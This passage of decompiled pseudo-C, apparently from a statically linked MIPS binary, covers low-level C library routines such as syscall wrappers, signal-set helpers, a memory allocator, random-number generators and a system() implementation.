    if (iVar5 != -1) {
      return iVar4;
    }
    if (*piVar3 != 2) {
      return iVar4;
    }
  }
  uVar6 = -param_3 & 3;
  *piVar3 = iVar9;
  if (uVar6 != 0) {
    bVar1 = param_4 < uVar6;
    param_4 = param_4 - uVar6;
    if (bVar1) {
      return 0x22;
    }
    param_3 = param_3 + uVar6;
  }
  *param_6 = -1;
  if ((3 < param_4) && (7 < param_4 - 4)) {
    piVar3 = (int *)(param_3 + 4);
    *(int *)(param_3 + 4) = param_3;
    *(undefined4 *)(param_3 + 8) = 0;
    if (0x1f < param_4 - 0xc) {
      param_4 = param_4 - 0x2c;
      if (param_4 < 0x100) {
        return 0x22;
      }
      piVar8 = (int *)(param_3 + 0x2c);
      (*(code *)PTR_FUN_00468b74)(piVar8,param_1,param_4);
      puVar2 = PTR_FUN_00468b78;
      *(int **)(param_3 + 0xc) = piVar8;
      *(undefined4 *)(param_3 + 0x10) = 0;
      iVar4 = (*(code *)puVar2)(param_1,param_3);
      if (iVar4 == 0) {
        (*(code *)PTR_FUN_004693b4)();
        (*(code *)PTR_FUN_00468fdc)(auStack_64,PTR_FUN_00469164,PTR_DAT_0046914c);
        (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046914c);
        uVar7 = *(undefined4 *)PTR_DAT_00468e94;
        (*(code *)PTR_FUN_00469214)(auStack_64,1);
        local_30 = 0;
        local_38 = piVar8;
        local_34 = param_4;
        iVar4 = (*(code *)PTR_FUN_00469240)(param_1,1,uVar7,PTR_DAT_00468f4c,&local_68,&local_54);
        iVar9 = 2;
        if (iVar4 < 0) {
          iVar4 = 1;
        }
        else {
          if ((local_44 + 4) * local_30 + 0x100U <= param_4) {
            if (local_30 != 0) {
              (*(code *)PTR_FUN_004690ec)(param_3 + 0x24,piVar8,local_30 * local_44);
              piVar3 = (int *)((int)piVar8 + local_30 * local_44);
              *piVar3 = param_3;
              iVar4 = local_30;
              while (iVar9 = iVar4 + -1, -1 < iVar9) {
                piVar3[iVar4] = (int)piVar8 + iVar9 * local_44 + -8;
                iVar4 = iVar9;
              }
              piVar3[local_30 + 1] = 0;
              param_4 = (int)piVar8 + (param_4 - (int)(piVar3 + local_30)) + -8;
              piVar8 = piVar3 + local_30 + 2;
            }
            (*(code *)PTR_FUN_00468b74)(piVar8,local_54,param_4);
            (*(code *)PTR_FUN_00468d34)(local_54);
            if (local_50 != 1) {
              (*(code *)PTR_FUN_00468d34)(local_68);
              *param_6 = 1;
              return 2;
            }
            (*(code *)PTR_FUN_00469090)(param_3,local_40,4);
            puVar2 = PTR_FUN_00468d34;
            param_2[2] = 2;
            *param_2 = (int)piVar8;
            param_2[3] = 4;
            param_2[4] = (int)piVar3;
            param_2[1] = param_3 + 0xc;
            (*(code *)puVar2)(local_68);
            goto LAB_00410f58;
          }
          (*(code *)PTR_FUN_00468d34)(local_54);
          (*(code *)PTR_FUN_00468d34)(local_68);
          iVar9 = 0x22;
          iVar4 = -1;
        }
        *param_6 = iVar4;
        return iVar9;
      }
      param_2[2] = 2;
      *param_2 = (int)piVar8;
      param_2[3] = 4;
      param_2[4] = (int)piVar3;
      param_2[1] = param_3 + 0xc;
LAB_00410f58:
      *param_5 = (int)param_2;
      *param_6 = 0;
      return 0;
    }
  }
  return 0x22;
}

// ---- FUN_00410fd0 @ 00410fd0 ----

undefined4 FUN_00410fd0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1048;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1048;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411030 @ 00411030 ----

undefined4 FUN_00411030(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x104a;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x104a;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411090 @ 00411090 ----

undefined4 FUN_00411090(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x104d;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x104d;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411110 @ 00411110 ----

undefined4 FUN_00411110(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x104f;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x104f;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411170 @ 00411170 ----

undefined4 FUN_00411170(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1050;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1050;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_004111f0 @ 004111f0 ----

undefined4 FUN_004111f0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1051;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1051;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411250 @ 00411250 ----

undefined4 FUN_00411250(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1052;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1052;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_004112b0 @ 004112b0 ----

undefined4 FUN_004112b0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1053;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1053;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411310 @ 00411310 ----

undefined4 FUN_00411310(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1054;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1054;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411390 @ 00411390 ----

undefined4 FUN_00411390(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1055;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1055;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411410 @ 00411410 ----

undefined4 FUN_00411410(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1057;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1057;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00411470 @ 00411470 ----

undefined4 FUN_00411470(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x80)) {
    uVar1 = (*(code *)PTR_FUN_0046917c)();
    return uVar1;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar2 = 0x16;
  return 0xffffffff;
}

// ---- FUN_004114e0 @ 004114e0 ----

undefined4 FUN_004114e0(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x80)) {
    uVar1 = (*(code *)PTR_LAB_00469348)();
    return uVar1;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar2 = 0x16;
  return 0xffffffff;
}

// ---- FUN_00411550 @ 00411550 ----

undefined4 FUN_00411550(undefined4 param_1)

{
  (*(code *)PTR_FUN_00469208)(param_1,0,0x80);
  return 0;
}

// ---- FUN_00411590 @ 00411590 ----

undefined4 FUN_00411590(undefined4 param_1)

{
  (*(code *)PTR_FUN_00469208)(param_1,0xff,0x80);
  return 0;
}

// ---- FUN_004115d0 @ 004115d0 ----

undefined4 FUN_004115d0(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x80)) {
    uVar1 = (*(code *)PTR_FUN_00468fd8)();
    return uVar1;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar2 = 0x16;
  return 0xffffffff;
}

// ---- FUN_00411640 @ 00411640 ----
undefined4 FUN_00411640(int param_1,int param_2)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 uVar3;
  int local_128;
  int local_124;
  undefined4 auStack_120 [34];
  undefined1 auStack_98 [4];
  undefined4 local_94;
  
  if (((param_2 == -1) || (param_1 < 1)) || (iVar2 = 0x20, local_124 = param_2, 0x7f < param_1)) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x16;
    uVar3 = 0xffffffff;
  }
  else {
    while( true ) {
      iVar2 = iVar2 + -1;
      if (iVar2 < 0) break;
      auStack_120[iVar2] = 0;
    }
    iVar2 = (*(code *)PTR_FUN_0046917c)(auStack_120,param_1);
    uVar3 = 0xffffffff;
    if (-1 < iVar2) {
      iVar2 = (*(code *)PTR_FUN_00468fd8)(PTR_DAT_00468b7c,param_1);
      local_128 = (uint)(iVar2 == 0) << 0x1c;
      iVar2 = (*(code *)PTR_FUN_00468b5c)(param_1,&local_128,auStack_98);
      uVar3 = local_94;
      if (iVar2 < 0) {
        uVar3 = 0xffffffff;
      }
    }
  }
  return uVar3;
}

// ---- FUN_00411740 @ 00411740 ----

bool FUN_00411740(int param_1,int param_2)

{
  return (1 << (param_2 - 1U & 0x1f) & *(uint *)((param_2 - 1U >> 5) * 4 + param_1)) != 0;
}

// ---- FUN_00411768 @ 00411768 ----

undefined4 FUN_00411768(int param_1,int param_2)

{
  uint *puVar1;
  
  puVar1 = (uint *)((param_2 - 1U >> 5) * 4 + param_1);
  *puVar1 = *puVar1 | 1 << (param_2 - 1U & 0x1f);
  return 0;
}

// ---- FUN_004117d0 @ 004117d0 ----

uint * FUN_004117d0(uint param_1)

{
  uint *puVar1;
  uint uVar2;
  undefined4 *puVar3;
  uint uVar4;
  uint uVar5;
  uint local_18 [2];
  
  if (param_1 == 0) {
    param_1 = 1;
  }
  else if (0xfffffff8 < param_1) goto LAB_00411988;
  local_18[0] = param_1 + 4;
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
  puVar1 = (uint *)(*(code *)PTR_FUN_00468e34)(PTR_PTR_004691e8,local_18);
  (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
  if (puVar1 == (uint *)0x0) {
    uVar4 = *(uint *)PTR_DAT_00468e90;
    if (uVar4 <= local_18[0]) {
      uVar4 = (local_18[0] + uVar4) - 1 & -uVar4;
    }
    (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468f1c);
    uVar2 = (*(code *)PTR_FUN_004692d8)(uVar4);
    if (uVar2 == 0xffffffff) {
      uVar5 = 0xffffffff;
    }
    else {
      uVar5 = uVar2 + 3 & 0xfffffffc;
      if (uVar2 != uVar5) {
        (*(code *)PTR_FUN_004692d8)(uVar5 - uVar2);
      }
    }
    (*(code *)PTR_FUN_00469164)(PTR_DAT_00468f1c);
    if (uVar5 == 0xffffffff) goto LAB_00411988;
    (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
    (*(code *)PTR_FUN_004692b0)(PTR_PTR_004691e8,uVar5,uVar4);
    puVar1 = (uint *)(*(code *)PTR_FUN_00468e34)(PTR_PTR_004691e8,local_18);
    (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
    if (puVar1 == (uint *)0x0) goto LAB_00411988;
  }
  *puVar1 = local_18[0];
  if (puVar1 + 1 != (uint *)0x0) {
    return puVar1 + 1;
  }
LAB_00411988:
  puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar3 = 0xc;
  return (uint *)0x0;
}

// ---- FUN_004119c0 @ 004119c0 ----

int FUN_004119c0(uint param_1,uint param_2)

{
  undefined4 *puVar1;
  int iVar2;
  uint uVar3;
  
  uVar3 = param_2 * param_1;
  if (param_1 != 0) {
    if (param_1 == 0) {
      trap(0x1c00);
    }
    if (param_2 != uVar3 / param_1) {
      puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar1 = 0xc;
      return 0;
    }
  }
  iVar2 = (*(code *)PTR_FUN_00469260)(uVar3);
  if (iVar2 != 0) {
    (*(code *)PTR_FUN_00469208)(iVar2,0,uVar3);
  }
  return iVar2;
}

// ---- FUN_00411a80 @ 00411a80 ----

void FUN_00411a80(int param_1)

{
  uint *puVar1;
  uint *puVar2;
  undefined *puVar3;
  undefined4 uVar4;
  uint uVar5;
  
  if (param_1 != 0) {
    uVar4 = *(undefined4 *)(param_1 + -4);
    (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
    puVar1 = (uint *)(*(code *)PTR_FUN_004692b0)(PTR_PTR_004691e8,param_1 + -4,uVar4);
    uVar5 = *puVar1;
    puVar3 = PTR_DAT_0046922c;
    if ((uint)(*(int *)PTR_DAT_00468e90 << 3) <= uVar5) {
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468f1c);
      puVar2 = (uint *)(*(code *)PTR_FUN_004692d8)(0);
      if (puVar1 + 3 == puVar2) {
        if (puVar1[1] != 0) {
          *(uint *)(puVar1[1] + 8) = puVar1[2];
        }
        if (puVar1[2] == 0) {
          *(uint *)PTR_PTR_004691e8 = puVar1[1];
        }
        else {
          *(uint *)(puVar1[2] + 4) = puVar1[1];
        }
        (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
        (*(code *)PTR_FUN_004692d8)((int)puVar1 + ((0xc - uVar5) - (int)(puVar1 + 3)));
        puVar3 = PTR_DAT_00468f1c;
      }
      else {
        (*(code *)PTR_FUN_00469164)(PTR_DAT_00468f1c);
        puVar3 = PTR_DAT_0046922c;
      }
    }
    (*(code *)PTR_FUN_00469164)(puVar3);
    return;
  }
  return;
}

// ---- FUN_00411c10 @ 00411c10 ----

int FUN_00411c10(uint *param_1,uint *param_2)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  
  uVar2 = *param_2 + 3 & 0xfffffffc;
  if (uVar2 < 0xc) {
    uVar2 = 0xc;
  }
  puVar1 = (uint *)*param_1;
  while( true ) {
    if (puVar1 == (uint *)0x0) {
      return 0;
    }
    uVar3 = *puVar1;
    if (uVar2 <= uVar3) break;
    puVar1 = (uint *)puVar1[1];
  }
  if (uVar3 < uVar2 + 0x2c) {
    if (puVar1[1] != 0) {
      *(uint *)(puVar1[1] + 8) = puVar1[2];
    }
    uVar2 = uVar3;
    if (puVar1[2] == 0) {
      *param_1 = puVar1[1];
    }
    else {
      *(uint *)(puVar1[2] + 4) = puVar1[1];
    }
  }
  else {
    *puVar1 = uVar3 - uVar2;
  }
  *param_2 = uVar2;
  return (int)puVar1 + (0xc - uVar3);
}

// ---- FUN_00411cd0 @ 00411cd0 ----

void FUN_00411cd0(int *param_1,int param_2,int param_3,int param_4)

{
  *(int *)(param_2 + 4) = param_4;
  *(int *)(param_2 + 8) = param_3;
  if (param_3 == 0) {
    *param_1 = param_2;
  }
  else {
    *(int *)(param_3 + 4) = param_2;
  }
  if (param_4 != 0) {
    *(int *)(param_4 + 8) = param_2;
  }
  return;
}

// ---- FUN_00411cfc @ 00411cfc ----

void FUN_00411cfc(int *param_1,int param_2,int param_3)

{
  if (param_3 == 0) {
    *param_1 = param_2;
  }
  else {
    *(int *)(param_3 + 4) = param_2;
  }
  *(int *)(param_2 + 8) = param_3;
  return;
}

// ---- FUN_00411d18 @ 00411d18 ----

int * FUN_00411d18(undefined4 *param_1,int *param_2,int param_3)

{
  undefined *puVar1;
  uint uVar2;
  uint uVar3;
  int *piVar4;
  int *piVar5;
  int *piVar6;
  int iVar7;
  
  puVar1 = PTR_LAB_00468b60;
  uVar3 = (int)param_2 + param_3;
  piVar4 = (int *)0x0;
  piVar5 = (int *)*param_1;
  do {
    if (piVar5 == (int *)0x0) {
LAB_00411e44:
      *(int *)(uVar3 - 0xc) = param_3;
      (*(code *)(puVar1 + 0x1cd0))(param_1,(int *)(uVar3 - 0xc),piVar4,piVar5);
      return (int *)(uVar3 - 0xc);
    }
    if (param_2 <= piVar5 + 3) {
      uVar2 = (int)piVar5 + (0xc - *piVar5);
      if (uVar2 <= uVar3) {
        iVar7 = *piVar5 + param_3;
        if (uVar2 == uVar3) {
          if ((piVar4 != (int *)0x0) && (param_2 == piVar4 + 3)) {
            iVar7 = iVar7 + *piVar4;
            (*(code *)(PTR_LAB_00468b60 + 0x1cfc))(param_1,piVar5,piVar4[2]);
          }
        }
        else {
          piVar6 = (int *)piVar5[1];
          if ((piVar6 == (int *)0x0) || (uVar3 != (int)piVar6 + (0xc - *piVar6))) {
            piVar5 = (int *)((int)piVar5 + param_3);
            (*(code *)(PTR_LAB_00468b60 + 0x1cd0))(param_1,piVar5,piVar4,piVar6);
          }
          else {
            iVar7 = iVar7 + *piVar6;
            (*(code *)(PTR_LAB_00468b60 + 0x1cfc))(param_1,piVar6,piVar4);
            piVar5 = piVar6;
          }
        }
        *piVar5 = iVar7;
        return piVar5;
      }
      goto LAB_00411e44;
    }
    piVar4 = piVar5;
    piVar5 = (int *)piVar5[1];
  } while( true );
}

// ---- thunk_FUN_00411eb0 @ 00411e90 ----

void thunk_FUN_00411eb0(void)

{
  (*(code *)PTR_FUN_00468ffc)();
  return;
}

// ---- FUN_00411eb0 @ 00411eb0 ----

undefined4 FUN_00411eb0(void)

{
  undefined *puVar1;
  undefined4 local_28;
  undefined1 auStack_24 [20];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_00468fdc)(auStack_24,PTR_FUN_00469164,PTR_00468b48 + -0x7630);
  (*(code *)PTR_FUN_0046934c)(puVar1 + -0x7630);
  (*(code *)PTR_FUN_004692ec)(PTR_00468b48 + -0x7590,&local_28);
  (*(code *)PTR_FUN_00469214)(auStack_24,1);
  return local_28;
}

// ---- FUN_00411f54 @ 00411f54 ----

int FUN_00411f54(undefined4 param_1)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined1 auStack_20 [16];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,PTR_00468b48 + -0x7630);
  (*(code *)PTR_FUN_0046934c)(puVar1 + -0x7630);
  iVar3 = *(int *)(PTR_00468b48 + -0x7588);
  iVar2 = (*(code *)PTR_FUN_004691a0)(param_1,PTR_00468b48 + -0x7590);
  iVar4 = 0;
  if (-1 < iVar2) {
    iVar4 = iVar3 + -4;
  }
  (*(code *)PTR_FUN_00469214)(auStack_20,1);
  return iVar4;
}

// ---- FUN_00412004 @ 00412004 ----

int FUN_00412004(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined *puVar1;
  int iVar2;
  undefined1 auStack_28 [16];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,PTR_00468b48 + -0x7630);
  (*(code *)PTR_FUN_0046934c)(puVar1 + -0x7630);
  iVar2 = *(int *)(PTR_00468b48 + -0x7588);
  (*(code *)PTR_FUN_004693a4)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00469214)(auStack_28,1);
  return iVar2 + -4;
}

// ---- FUN_004120d4 @ 004120d4 ----

void FUN_004120d4(undefined4 param_1)

{
  undefined *puVar1;
  undefined1 auStack_20 [16];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,PTR_00468b48 + -0x7630);
  (*(code *)PTR_FUN_0046934c)(puVar1 + -0x7630);
  (*(code *)PTR_FUN_00469158)(param_1,PTR_00468b48 + -0x7590);
  (*(code *)PTR_FUN_00469214)(auStack_20,1);
  return;
}

// ---- FUN_00412180 @ 00412180 ----

undefined4 FUN_00412180(int *param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  undefined4 uVar7;
  
  piVar5 = param_1 + 1;
  iVar3 = param_2[2];
  if (param_2[3] == 0) {
    *(undefined4 *)(iVar3 + -4) = 0;
  }
  else {
    *(int *)(iVar3 + -4) = (param_2[1] - iVar3 >> 2) * 5 + param_2[3];
  }
  uVar4 = *param_1 % 5;
  uVar7 = 0;
  if (uVar4 < 5) {
    iVar3 = *(int *)((int)(PTR_LAB_00468b50 + uVar4 * 4 + 0x2180) + 0x14);
    iVar6 = *(int *)(PTR_LAB_00468b50 + uVar4 * 4 + 0x2180);
    param_2[5] = iVar6;
    param_2[4] = iVar3;
    param_2[3] = uVar4;
    if (uVar4 != 0) {
      iVar2 = *param_1;
      if (iVar3 == 0) {
        trap(0x1c00);
      }
      param_2[1] = piVar5 + iVar2 / 5;
      *param_2 = piVar5 + (iVar2 / 5 + iVar6) % iVar3;
    }
    param_2[6] = piVar5 + iVar3;
    param_2[2] = piVar5;
  }
  else {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar7 = 0xffffffff;
    *puVar1 = 0x16;
  }
  return uVar7;
}

// ---- FUN_004122bc @ 004122bc ----

undefined4 FUN_004122bc(undefined4 *param_1,uint *param_2)

{
  uint uVar1;
  uint *puVar2;
  int iVar3;
  int *piVar4;
  uint *puVar5;
  uint *puVar6;
  uint *puVar7;
  uint *puVar8;
  
  puVar8 = (uint *)param_1[2];
  if (param_1[3] == 0) {
    uVar1 = *puVar8 * 0x41c64e6d + 0x3039 & 0x7fffffff;
    *puVar8 = uVar1;
    *param_2 = uVar1;
  }
  else {
    piVar4 = (int *)*param_1;
    puVar2 = (uint *)param_1[6];
    puVar5 = (uint *)((int *)param_1[1] + 1);
    puVar6 = (uint *)(piVar4 + 1);
    iVar3 = *piVar4 + *(int *)param_1[1];
    *piVar4 = iVar3;
    *param_2 = iVar3 >> 1 & 0x7fffffff;
    puVar7 = puVar8;
    if ((puVar6 < puVar2) && (puVar7 = puVar6, puVar2 <= puVar5)) {
      puVar5 = puVar8;
    }
    param_1[1] = puVar5;
    *param_1 = puVar7;
  }
  return 0;
}

// ---- FUN_0041236c @ 0041236c ----

undefined4 FUN_0041236c(int param_1,undefined4 *param_2)

{
  bool bVar1;
  undefined4 uVar2;
  uint uVar3;
  int *piVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  undefined1 auStack_18 [8];
  
  uVar3 = param_2[3];
  if (uVar3 < 5) {
    piVar5 = (int *)param_2[2];
    if (param_1 == 0) {
      param_1 = 1;
    }
    *piVar5 = param_1;
    if (uVar3 != 0) {
      iVar6 = param_2[4];
      iVar7 = 1;
      piVar4 = piVar5;
      while( true ) {
        bVar1 = iVar6 <= iVar7;
        piVar4 = piVar4 + 1;
        iVar7 = iVar7 + 1;
        if (bVar1) break;
        param_1 = param_1 * 0x41a7 + (param_1 / 0x1f31d) * -0x7fffffff;
        if (param_1 < 0) {
          param_1 = param_1 + 0x7fffffff;
        }
        *piVar4 = param_1;
      }
      iVar6 = iVar6 * 10;
      *param_2 = piVar5 + param_2[5];
      param_2[1] = piVar5;
      while( true ) {
        iVar6 = iVar6 + -1;
        if (iVar6 < 0) break;
        (*(code *)PTR_FUN_004692ec)(param_2,auStack_18);
      }
    }
    uVar2 = 0;
  }
  else {
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_004124e0 @ 004124e0 ----

undefined4 FUN_004124e0(undefined4 param_1,int *param_2,uint param_3,int param_4)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  
  puVar1 = PTR_FUN_00469158;
  if (param_3 < 0x80) {
    if (param_3 < 0x20) {
      iVar5 = 0;
      if (param_3 < 8) {
        puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
        puVar1 = PTR_FUN_00468e48;
        *puVar2 = 0x16;
        puVar2 = (undefined4 *)(*(code *)puVar1)();
        *puVar2 = 0x16;
        return 0xffffffff;
      }
    }
    else {
      iVar5 = (0x3f < param_3) + 1;
    }
  }
  else {
    iVar5 = (0xff < param_3) + 3;
  }
  iVar4 = *(int *)((int)(PTR_LAB_00468b50 + iVar5 * 4 + 0x2180) + 0x14);
  piVar6 = param_2 + 1;
  uVar3 = *(undefined4 *)(PTR_LAB_00468b50 + iVar5 * 4 + 0x2180);
  *(int *)(param_4 + 0x10) = iVar4;
  *(undefined4 *)(param_4 + 0x14) = uVar3;
  *(int **)(param_4 + 0x18) = piVar6 + iVar4;
  *(int *)(param_4 + 0xc) = iVar5;
  *(int **)(param_4 + 8) = piVar6;
  (*(code *)puVar1)(param_1,param_4);
  *param_2 = 0;
  if (iVar5 != 0) {
    *param_2 = (*(int *)(param_4 + 4) - (int)piVar6 >> 2) * 5 + iVar5;
  }
  return 0;
}

// ---- FUN_00412630 @ 00412630 ----

undefined4 FUN_00412630(int param_1)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  int iVar4;
  code *pcVar5;
  undefined4 local_20 [2];
  
  if (param_1 == 0) {
    local_20[0] = 1;
  }
  else {
    uVar1 = (*(code *)PTR_FUN_00468b80)(3,1);
    uVar2 = (*(code *)PTR_FUN_00468b80)(2,1);
    uVar3 = (*(code *)PTR_FUN_00468b80)(0x12,0);
    iVar4 = (*(code *)PTR_FUN_00468b84)();
    if (iVar4 < 0) {
      (*(code *)PTR_FUN_00468b80)(3,uVar1);
      (*(code *)PTR_FUN_00468b80)(2,uVar2);
      (*(code *)PTR_FUN_00468b80)(0x12,uVar3);
      local_20[0] = 0xffffffff;
    }
    else {
      pcVar5 = (code *)PTR_FUN_00468b80;
      if (iVar4 == 0) {
        (*(code *)PTR_FUN_00468b80)(3,0);
        (*(code *)PTR_FUN_00468b80)(2,0);
        (*(code *)PTR_FUN_00468b80)(0x12,0);
        (*(code *)PTR_FUN_0046915c)
                  (PTR_LAB_00468b50 + 0x934,PTR_LAB_00468b50 + 0x93c,PTR_LAB_00468b50 + 0x940,
                   param_1,0);
        pcVar5 = (code *)PTR_FUN_00468f58;
        (*(code *)PTR_FUN_00468f58)(0x7f);
      }
      (*pcVar5)(3,1);
      (*(code *)PTR_FUN_00468b80)(2,1);
      iVar4 = (*(code *)PTR_FUN_00468ff0)(iVar4,local_20,0,0);
      if (iVar4 == -1) {
        local_20[0] = 0xffffffff;
      }
      (*(code *)PTR_FUN_00468b80)(3,uVar1);
      (*(code *)PTR_FUN_00468b80)(2,uVar2);
      (*(code *)PTR_FUN_00468b80)(0x12,uVar3);
    }
  }
  return local_20[0];
}

// ---- FUN_00412870 @ 00412870 ----

void FUN_00412870(undefined4 param_1)

{
  (*(code *)PTR_LAB_00468dc4)(param_1,0,10);
  return;
}

// ---- FUN_00412b00 @ 00412b00 ----

undefined4 FUN_00412b00(undefined4 param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined *puVar4;
  undefined1 auStack_20 [16];
  
  (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,PTR_DAT_00468ed4);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468ed4);
  if (*(code **)PTR_DAT_00468b88 != (code *)0x0) {
    (**(code **)PTR_DAT_00468b88)(param_1);
  }
  uVar3 = 1;
  (*(code *)PTR_FUN_00469214)(auStack_20);
  (*(code *)PTR_FUN_00469368)();
  if (PTR_FUN_00468b8c != (undefined *)0x0) {
    (*(code *)PTR_FUN_00468b8c)();
  }
  puVar4 = PTR_FUN_00468f58;
  (*(code *)PTR_FUN_00468f58)();
  puVar1 = (undefined4 *)(**(code **)(puVar4 + 0x56644))();
  uVar2 = 0xffffffff;
  if (puVar1 != (undefined4 *)0x0) {
    *puVar1 = 2;
    puVar1[1] = param_1;
    puVar1[2] = uVar3;
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_00412bf0 @ 00412bf0 ----

undefined4 FUN_00412bf0(undefined4 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  puVar1 = (undefined4 *)(*(code *)PTR_FUN_00469234)();
  uVar2 = 0xffffffff;
  if (puVar1 != (undefined4 *)0x0) {
    *puVar1 = 2;
    puVar1[1] = param_1;
    puVar1[2] = param_2;
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_00412c60 @ 00412c60 ----

void FUN_00412c60(undefined4 param_1,int param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int local_res8;
  undefined4 local_resc;
  int *local_10;
  
  iVar4 = 0;
  local_10 = &local_res8;
  do {
    iVar1 = *local_10;
    iVar4 = iVar4 + 1;
    local_10 = local_10 + 1;
  } while (iVar1 != 0);
  piVar2 = (int *)(&stack0xffffffe8 + -(iVar4 * 4 + 0x12U & 0xfffffff8));
  *piVar2 = param_2;
  piVar3 = piVar2;
  local_10 = &local_res8;
